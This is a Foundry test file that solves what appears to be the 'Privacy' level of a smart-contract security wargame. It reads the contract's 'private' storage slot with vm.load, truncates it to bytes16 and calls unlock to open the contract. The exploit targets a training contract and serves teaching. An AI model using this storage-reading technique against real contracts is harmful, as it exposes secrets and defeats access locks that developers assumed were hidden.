//SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "../../src/levels/Level12_Privacy.sol";

contract Level12Test is Test {
    Privacy public privacy;

    function setUp() public {
        privacy = new Privacy([bytes32(uint256(0xAA)), bytes32(uint256(0xBB)), bytes32(uint256(0xCC))]);
    }

    function test_Exploit() public {
        bytes16 pass = bytes16(vm.load(address(privacy), bytes32(uint256(5))));
        console.log(privacy.locked());
        privacy.unlock(pass);
        console.log(privacy.locked());

        assertEq(privacy.locked(), false, "test not pass");
    }
}
